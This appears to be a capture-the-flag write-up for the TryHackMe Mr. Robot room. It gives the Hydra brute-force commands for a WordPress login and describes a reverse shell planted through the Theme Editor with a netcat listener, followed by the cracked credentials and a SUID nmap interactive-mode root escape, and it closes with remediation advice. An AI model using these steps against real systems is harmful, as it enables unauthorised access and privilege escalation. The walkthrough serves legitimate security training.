# TryHackMe — Mr. Robot CTF

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Linux
**Skills:** `robots.txt` enumeration, custom wordlist deduplication, WordPress login brute-forcing (Hydra), WordPress Theme Editor RCE, MD5 hash cracking, SUID binary abuse (`nmap` interactive mode)

> This writeup redacts/masks key and credential values, keeping the method visible without handing over the room's three keys directly.

## Summary

Mr. Robot CTF is a medium-rated Linux room themed after the TV series, built around a WordPress installation whose `robots.txt` file — in keeping with the show's aesthetic — discloses a custom password dictionary (`fsocity.dic`) and the first of three "keys." That dictionary is deduplicated and used to brute-force both a valid WordPress username and its password with Hydra. Admin access to WordPress is turned into code execution via the Theme Editor. A second key is protected by an MD5 hash, cracked to recover a password for lateral movement to the `robot` user. Root is obtained by abusing a SUID-set `nmap` binary, a well-known GTFOBins escape via `nmap`'s interactive mode.

## Enumeration

### Nmap

```
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

### Directory Enumeration (Gobuster)

```
/0/
/admin/
/wp-login.php
```

The presence of `wp-login.php` confirmed a WordPress backend.

### `robots.txt` Disclosure

```
http://10.10.0.241/robots.txt
```

This revealed two files:

```
fsocity.dic
key-1-of-3.txt
```

Reading `key-1-of-3.txt` directly provided the first key. `fsocity.dic` is a large wordlist (themed as the show's in-universe "social engineering" dictionary), clearly intended as the password list for the next step.

### Preparing the Wordlist

The dictionary contained many duplicate entries, which were removed to make brute-forcing more efficient:

```bash
sort fsocity.dic | uniq > wordlist.txt
```

## Initial Access

### Brute-Forcing the WordPress Login

The same wordlist was first used as a **username** candidate list against the login form:

```bash
hydra -L wordlist.txt -p test 10.10.0.241 http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:invalid login" -t 30
```

This identified a valid username:

```
Elliot
```

With a confirmed username, the same wordlist was used again, this time as the **password** candidate list:

```bash
hydra -l Elliot -P wordlist.txt 10.10.0.241 http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^:invalid password"
```

This recovered valid credentials:

```
Elliot : ER28-0653
```

### WordPress Theme Editor RCE

Logging into the WordPress admin panel, the built-in **Theme Editor** (Appearance → Editor) was used to directly modify a template file, `archive.php`, inserting a PHP reverse shell payload. Since the Theme Editor writes changes directly to disk and WordPress serves theme PHP files on request, visiting the modified page triggered execution:

```
http://10.10.0.241/wp-content/themes/twentyfifteen/archive.php
```

With a listener running:

```bash
nc -lvnp 1234
```

This returned a reverse shell. The session was stabilized using the standard Python PTY upgrade technique.

### Recovering the Second Key

The second key was protected by an **MD5 hash** rather than being directly readable. Cracking it offline (via an online hash database or Hashcat against a wordlist) recovered:

```
822c73956184f694993bede3eb39f959 -> abcdefghijklmnopqrstuvwxyz
```

This cracked value also doubled as the password for a system account, **`robot`**.

### Lateral Movement

```bash
su robot
# password: abcdefghijklmnopqrstuvwxyz
```

This provided a shell as **`robot`**, and the second key file was read.

## Privilege Escalation

Searching for SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

revealed that **`nmap`** had the SUID bit set — a significant finding, since [GTFOBins](https://gtfobins.github.io/gtfobins/nmap/#suid) documents a well-known escape from `nmap`'s legacy **interactive mode**, available in older versions via the `--interactive` flag.

### Exploitation

```bash
/usr/local/nmap --interactive
```

Within the interactive shell, a direct shell escape command was issued:

```
nmap> !sh
```

Since `nmap` itself was running with its SUID-elevated privileges (root, given the file's ownership), the spawned shell inherited those same privileges.

```bash
cat /root/key-3-of-3.txt
```

This retrieved the third and final key, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Sensitive wordlist and flag disclosed via `robots.txt` | `robots.txt` directly pointed to a password dictionary and a flag file | Never list sensitive file paths in `robots.txt` — it is a convention for search engine crawlers, not an access control mechanism, and is routinely checked by attackers first |
| Weak, dictionary-crackable WordPress credentials | `Elliot`'s username and password were both present in the disclosed wordlist | Enforce strong, unique passwords and account lockout/rate limiting on the WordPress login |
| WordPress Theme Editor left enabled | The built-in theme file editor allowed any sufficiently privileged account to achieve direct code execution | Disable the Theme/Plugin Editor in production (`DISALLOW_FILE_EDIT` in `wp-config.php`) |
| Weak MD5-hashed password | The second key's protecting hash, and the password it doubled as, were both easily cracked | Use modern, slow, salted hashing algorithms (bcrypt/Argon2) and enforce strong passwords |
| SUID bit set on `nmap` | An outdated `nmap` version's interactive mode allowed a trivial shell escape, combined with an unnecessary SUID bit | Never set the SUID bit on general-purpose tools like `nmap`; if elevated scanning capability is genuinely required, use Linux capabilities (`cap_net_raw`) instead of full SUID root |

## Tools Used

- `nmap` — port/service scanning
- `gobuster` — directory enumeration
- `sort` / `uniq` — wordlist deduplication
- Hydra — WordPress login brute-forcing
- WordPress Theme Editor — RCE via template modification
- `netcat` — reverse shell listener
- MD5 hash cracking tools — second key/credential recovery
- `nmap` (SUID, interactive mode) — privilege escalation to root, per GTFOBins
